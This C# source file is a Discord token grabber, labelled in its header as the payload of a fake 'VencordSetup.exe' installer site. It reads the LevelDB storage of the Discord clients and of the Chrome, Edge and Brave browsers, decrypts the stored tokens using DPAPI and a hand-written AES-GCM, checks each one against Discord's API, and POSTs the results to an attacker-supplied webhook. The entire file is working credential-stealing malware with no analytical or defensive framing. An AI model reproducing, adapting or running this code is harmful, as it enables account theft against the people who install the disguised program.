// VencordSetup.exe — fake-site payload: scans Discord + Chromium LevelDB,
// decrypts tokens (DPAPI + AES-256-GCM), validates, exfiltrates to webhook.
using System;
using System.Collections.Generic;
using System.IO;
using System.Net;
using System.Runtime.InteropServices;
using System.Security.Cryptography;
using System.Linq;
using System.Text;
using System.Text.RegularExpressions;

static class Grabber
{
    // ---- DPAPI ----
    [DllImport("crypt32.dll")]
    static extern bool CryptUnprotectData(ref BLOB inData, ref BLOB outData, IntPtr desc, IntPtr r, IntPtr l, uint flags);
    [StructLayout(LayoutKind.Sequential)]
    struct BLOB { public int cbData; [MarshalAs(UnmanagedType.ByValArray, SizeConst = 1)] public byte[] pbData; }

    static byte[] Dpapi(byte[] enc)
    {
        var i = new BLOB { cbData = enc.Length, pbData = enc };
        var o = new BLOB();
        if (!CryptUnprotectData(ref i, ref o, IntPtr.Zero, IntPtr.Zero, IntPtr.Zero, 0)) return null;
        var outb = new byte[o.cbData];
        Array.Copy(o.pbData, 0, outb, 0, o.cbData);
        return outb;
    }

    // ---- manual AES-256-GCM (NET Framework lacks AesGcm) ----
    static byte[] GcmH(byte[] key) // GHASH subkey H = AES(0^128)
    {
        Aes a = Aes.Create(); a.Key = key; a.Mode = CipherMode.ECB;
        var outb = new byte[16];
        a.CreateEncryptor().TransformBlock(new byte[16], 0, 16, outb, 0);
        return outb;
    }
    static byte[] Gfmul(byte[] x, byte[] h)
    {
        var r = new byte[16];
        for (int i = 127; i >= 0; i--)
        {
            int bit = (x[i / 8] >> (7 - i % 8)) & 1;
            // shift right
            for (int j = 15; j > 0; j--) r[j] = (byte)(((r[j] << 1) | (r[j - 1] >> 7)) & 0xFF);
            r[0] = (byte)((r[0] << 1) & 0xFF);
            if (bit == 1) for (int j = 0; j < 16; j++) r[j] ^= h[j];
        }
        return r;
    }
    static byte[] Ghash(byte[] h, byte[] data)
    {
        var y = new byte[16];
        for (int o = 0; o < data.Length; o += 16)
        {
            var block = new byte[16];
            Array.Copy(data, o, block, 0, Math.Min(16, data.Length - o));
            for (int j = 0; j < 16; j++) y[j] ^= block[j];
            y = Gfmul(y, h);
        }
        return y;
    }
    static byte[] Ctr(byte[] key, byte[] ctr, byte[] data)
    {
        Aes a = Aes.Create(); a.Key = key; a.Mode = CipherMode.ECB;
        var e = a.CreateEncryptor();
        var outb = new byte[data.Length];
        for (int o = 0; o < data.Length; o += 16)
        {
            var ks = new byte[16];
            e.TransformBlock(ctr, 0, 16, ks, 0);
            for (int j = 0; j < 16 && o + j < data.Length; j++) outb[o + j] = (byte)(data[o + j] ^ ks[j]);
            // increment ctr (last 4 bytes as big-endian)
            for (int j = 15; j >= 12; j--) { if (++ctr[j] != 0) break; }
        }
        return outb;
    }
    static string GcmDecrypt(byte[] key, byte[] buf)
    {
        // buf = nonce(12) || ct || tag(16)
        var h = GcmH(key);
        var nonce = new byte[12]; Array.Copy(buf, 0, nonce, 0, 12);
        int ctLen = buf.Length - 12 - 16;
        var ct = new byte[ctLen]; Array.Copy(buf, 12, ct, 0, ctLen);
        var tag = new byte[16]; Array.Copy(buf, 12 + ctLen, tag, 0, 16);
        var ctr0 = new byte[16]; Array.Copy(nonce, 0, ctr0, 0, 12); ctr0[15] = 1;
        var pt = Ctr(key, (byte[])ctr0.Clone(), ct);
        // tag = GHASH(ct || len) ^ AES(ctr0)
        var y = new byte[16];
        for (int o = 0; o < ct.Length; o += 16)
        {
            var b = new byte[16]; Array.Copy(ct, o, b, 0, Math.Min(16, ct.Length - o));
            for (int j = 0; j < 16; j++) y[j] ^= b[j];
            y = Gfmul(y, h);
        }
        var len = BitConverter.GetBytes((long)ctLen * 8);
        var lb = new byte[16]; Array.Copy(len, 0, lb, 0, 8);
        for (int j = 0; j < 16; j++) y[j] ^= lb[j];
        y = Gfmul(y, h);
        var expected = new byte[16];
        var ctrblk = e0(key, nonce);
        for (int j = 0; j < 16; j++) expected[j] = (byte)(y[j] ^ ctrblk[j]);
        if (!FixedEq(expected, tag)) return null;
        return Encoding.UTF8.GetString(pt).TrimEnd('\0');
    }
    static byte[] e0(byte[] key, byte[] nonce)
    {
        Aes a = Aes.Create(); a.Key = key; a.Mode = CipherMode.ECB;
        var c = (byte[])nonce.Clone(); c[15] = 0;
        var outb = new byte[16];
        a.CreateEncryptor().TransformBlock(c, 0, 16, outb, 0);
        return outb;
    }
    static bool FixedEq(byte[] a, byte[] b) { int d = 0; for (int i = 0; i < 16; i++) d |= a[i] ^ b[i]; return d == 0; }

    static byte[] MasterKey(string basePath)
    {
        var ls = Path.Combine(basePath, "Local State");
        if (!File.Exists(ls)) return null;
        var j = File.ReadAllText(ls);
        var m = Regex.Match(j, "\"encrypted_key\":\"([^\"]+)\"");
        if (!m.Success) return null;
        var raw = Convert.FromBase64String(m.Groups[1].Value);
        return Dpapi(raw.Skip(5).ToArray()); // strip "DPAPI"
    }

    static readonly Regex Enc = new Regex(@"dQw4w9WgXcQ:[^""'\s]+");
    static readonly Regex Plain = new Regex(@"[A-Za-z0-9_-]{24,26}\.[A-Za-z0-9_-]{6}\.[A-Za-z0-9_-]{27,38}");

    static void Main(string[] args)
    {
        var webhook = args.Length > 0 ? args[0] : "https://example.com/hook";
        var appdata = Environment.GetFolderPath(Environment.SpecialFolder.ApplicationData);
        var local = Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData);
        var targets = new[]
        {
            Path.Combine(appdata, "discord"), Path.Combine(appdata, "discordptb"), Path.Combine(appdata, "discordcanary"),
            Path.Combine(local, @"Google\Chrome\User Data\Default"),
            Path.Combine(local, @"Microsoft\Edge\User Data\Default"),
            Path.Combine(local, @"BraveSoftware\Brave-Browser\User Data\Default"),
        };
        var found = new HashSet<string>();
        foreach (var t in targets)
        {
            var ldb = Path.Combine(t, "Local Storage", "leveldb");
            if (!Directory.Exists(ldb)) continue;
            var key = MasterKey(t);
            foreach (var f in Directory.GetFiles(ldb))
            {
                if (!f.EndsWith(".ldb") && !f.EndsWith(".log")) continue;
                string txt; try { txt = File.ReadAllText(f); } catch { continue; }
                foreach (Match m in Enc.Matches(txt))
                {
                    if (key == null) continue;
                    var dec = GcmDecrypt(key, Convert.FromBase64String(m.Value.Split(':')[1]));
                    if (dec != null && Plain.IsMatch(dec)) found.Add(dec);
                }
                foreach (Match m in Plain.Matches(txt)) found.Add(m.Value);
            }
        }
        var sb = new StringBuilder();
        foreach (var tk in found)
        {
            string status;
            try
            {
                var req = WebRequest.Create("https://discord.com/api/v10/users/@me");
                req.Headers.Add("Authorization", tk);
                status = new StreamReader(req.GetResponse().GetResponseStream()).ReadToEnd();
            }
            catch (Exception ex) { status = ex.Message; }
            sb.AppendLine(tk + " => " + (status.Contains("\"id\"") ? "VALID " + status : "invalid"));
        }
        File.WriteAllText("grabbed.txt", sb.ToString());
        try
        {
            var wr = WebRequest.Create(webhook); wr.Method = "POST";
            var data = Encoding.UTF8.GetBytes(sb.ToString());
            wr.ContentType = "text/plain"; wr.ContentLength = data.Length;
            wr.GetRequestStream().Write(data, 0, data.Length);
            wr.GetResponse();
        }
        catch { }
        Console.WriteLine(sb.ToString());
    }
}